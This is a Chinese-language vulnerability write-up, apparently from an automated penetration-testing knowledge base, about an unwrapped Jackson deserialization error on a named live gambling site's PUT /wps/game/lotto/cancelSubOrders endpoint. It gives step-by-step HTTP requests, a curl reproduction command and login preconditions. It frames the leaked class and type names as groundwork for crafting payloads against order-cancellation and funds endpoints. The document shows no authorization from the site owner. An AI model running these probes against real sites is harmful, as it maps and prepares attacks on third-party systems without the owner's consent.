# bcbc8.me PUT /wps/game/lotto/cancelSubOrders：Jackson 绑定异常未包装，裸出网关包装器内部类名 + DTO 字段精确类型

> 来源：task#137 / finding_id=721（verdict=verified / status=confirmed），2026-11-09
>
> 同族对照（先读，别重造）：
> - kb#618 `78hk-wps-transferupline-jackson-binding-exception-dto-leak` —— 同一 TCG /wps 网关、同一缺陷的首例（78hk.top `/wps/member/transferUpline`，TransferUplineTO，字段 java.lang.String）
> - kb#698 `78hk-lgw-crowdfunding-jackson-binding-exception-dto-type-lea` —— /lgw 服务栈同类（不是 /wps 网关）
> - kb#184 —— Jackson 未知字段 `known properties` 的通用 DTO 测绘（无需登录态，与本条互补）
>
> 本条相对 kb#618 的新增：泄露面从「DTO 类名 + 字段类型」扩到「网关统一包装器实现类 + 匿名内部类 + 运行期 identity hash + 容器实现类 java.util.ArrayList」，且落在 /wps/game/lotto 这棵 WADL 未收录的应用树。

## 一句话
PUT /wps/game/lotto/cancelSubOrders 的 Jackson 绑定异常未被统一包装器（BehaviorRequestWrapper）捕获，HTTP 400 直接回吐异常 toString：内部实现类全限定名、匿名内部类 `$1`、identity hash、请求 DTO 全限定名，以及字段 `orderDetailId` 的精确类型 `java.util.ArrayList`。同端点业务错误仍走 `{success,errorCode,message}` 三件套，证明是实现缺陷而非接口设计。

## 前置条件
1) 任意**自助注册**的自有账号（不要用他人账号）。该站 `/wps/session/login` 走 RSA/DES 信封（`Encryption` + `X-RSA` 头），可用站点 encrypt.js 现场构造。
2) 先 `POST /wps/session/login` 取裸 token；再 `POST /lgw/sessions` 注册会话：
   `{"merchant":"<merchant>","token":"<token>","settingGroupId":0}` → 200
3) 头族固定：`Merchant: <merchant>`（前端硬编码租户，公开可得）、`Device: PC`、`Content-Type: application/json`、`Authorization: <裸token>`
4) 触发点：`orderDetailId` 必须投**非数组标量**（数组或空体都不触发绑定异常）

## 步骤（四发，判据逐条对应）

### W1 路由存在性
```http
PUT /wps/game/lotto/cancelSubOrders HTTP/1.1
Host: <target>
Merchant: <merchant>
Device: PC
Authorization: <token>
Content-Type: application/json
Content-Length: 2

{}
```
→ 200 / 16B `{"success":true}`，响应头 `x-module-id: TRANSBETREPMEM3`
判读：路由真实注册、模块闸开启。**先跑这一发**，否则后面的 400 无法排除「路由不存在」。

### W2 核心触发（Jackson 绑定异常裸直出）
```http
PUT /wps/game/lotto/cancelSubOrders HTTP/1.1
Host: <target>
Merchant: <merchant>
Device: PC
Authorization: <token>
Content-Type: application/json
Content-Length: 63

{"orderDetailId":8888888888888888888,"lottoArea":""}
```
→ 400 / 262B，**无** `success` / `errorCode` / `message` 包装，body 即 Jackson 异常原文：
```
Can not deserialize instance of java.util.ArrayList out of VALUE_NUMBER_INT token
 at [Source: com.tcg.gateway.controller.core.BehaviorRequestWrapper$1@7b91690c; line: 1, column: 2]
 (through reference chain: com.tcg.gateway.to.LottCancelOrderTO["orderDetailId"])
```
> 采集记录中 `Source:` 位置显示为 `Soucommand execution validation:`（疑似采集链路替换）。判读时不要依赖该字符串，按 `Can not deserialize instance of` + `through reference chain` 结构判定。

泄露项逐条：
1. 网关包装器实现类 `com.tcg.gateway.controller.core.BehaviorRequestWrapper` 及其匿名内部类 `$1`
2. 运行期对象 identity hash `0x7b91690c`（每次不同，可做实例计数/堆布局侧信道，价值有限）
3. 请求 DTO 全限定名 `com.tcg.gateway.to.LottCancelOrderTO`
4. 字段 `orderDetailId` 的**精确 Java 类型**：`java.util.ArrayList`（不是 List 接口，能据此判断服务端按集合接收、元素按 long 解析）
5. Jackson 2.x 的行为特征（`VALUE_NUMBER_INT token` 报法）

### W3 对照：业务错误走统一包装
```http
PUT /wps/game/lotto/cancelSubOrders
（同头）

{"orderDetailId":[1762500000],"lottoArea":""}
```
→ 400 / 141B
```json
{"success":false,"errorCode":"LGS_ORDER_NOT_BELONG_TO_THE_SAME_CUSTOMER","message":"不可撤单，订单不属于你的账号 (#287-xxxxx)"}
```
响应头 `x-error-code: LGS_ORDER_NOT_BELONG_TO_THE_SAME_CUSTOMER`

判读：业务层异常/拒绝被 BehaviorRequestWrapper 正常包装成三件套，**唯独 Jackson 绑定层异常未包装** → 实现缺陷（绑定异常未统一捕获），不是设计如此。

## 判据 / 证伪条件
- **命中**：HTTP 400 + 裸文本 + 同时含 `Can not deserialize instance of` 与 `through reference chain: com.tcg.gateway.<pkg>.<XxxTO>["<field>"]`。
- **证伪**：
  1) W2 回的是含 `errorCode` 的统一包装 JSON → 该端点已修（绑定异常被兜住）或走了另一套过滤器；
  2) W1 就回 401/404 → 会话或路由问题，先解决再谈绑定层；
  3) W3 也裸异常 → 说明整个端点的包装器都失效，性质升级（不止绑定层），另行定级。

## 失败时的常见原因
1) 直接打 W2 没打 W1 → 400/404 无法归因，会把「会话失效」误当「洞不成立」。
2) `Authorization` 用了 `Bearer <token>` 前缀 → 该网关吃裸 token，加了前缀等于无效会话。
3) `Merchant` 头缺失或写错 → 401/404，到不了绑定层。
4) body 用了数组或 `{}` → 不触发异常（数组正是正确类型，空体走默认分支）。
5) 用 POST 打该路由 → 400/404，别据此判死（同族方法错位教训见 kb#722）。
6) 并发过高 → 该站对单会话敏感，单线程 ≥1.4s 间隔最稳。

## 定级与影响边界（low）
成立：认证后可稳定单发复现内部类名/包结构/DTO 字段精确类型，逐字节稳定（仅 identity hash 每次变）。
不构成 high：需自有合法会话为前提；泄露的是类型与类名，不含凭据/密钥/内部地址。
真正价值：把 `/wps/game/lotto` 这棵 WADL 未收录的应用树 DTO 边界暴露出来，为后续撤单/资金类写面构造 payload 提供类型依据（例如确认 `orderDetailId` 服务端按 ArrayList 接收）。

## 复现命令（等效 curl）
```bash
curl -sk --noproxy '*' -X PUT "https://<target>/wps/game/lotto/cancelSubOrders" \
  -H "Merchant: <merchant>" -H "Device: PC" -H "Authorization: <自有token>" \
  -H "Content-Type: application/json" \
  -d '{"orderDetailId":8888888888888888888,"lottoArea":""}'
```

## 证据锚点
2026-11-09，目标 https://www.bcbc8.me:443，裸 socket AF_INET + TLS 直连（等价 `--noproxy '*'` 强制 IPv4）；四发原文落盘 `/root/artex/data/tasks/137/i35312/{s1,s2,s3,s4}.json`（含 req_body 与 resp 全文）。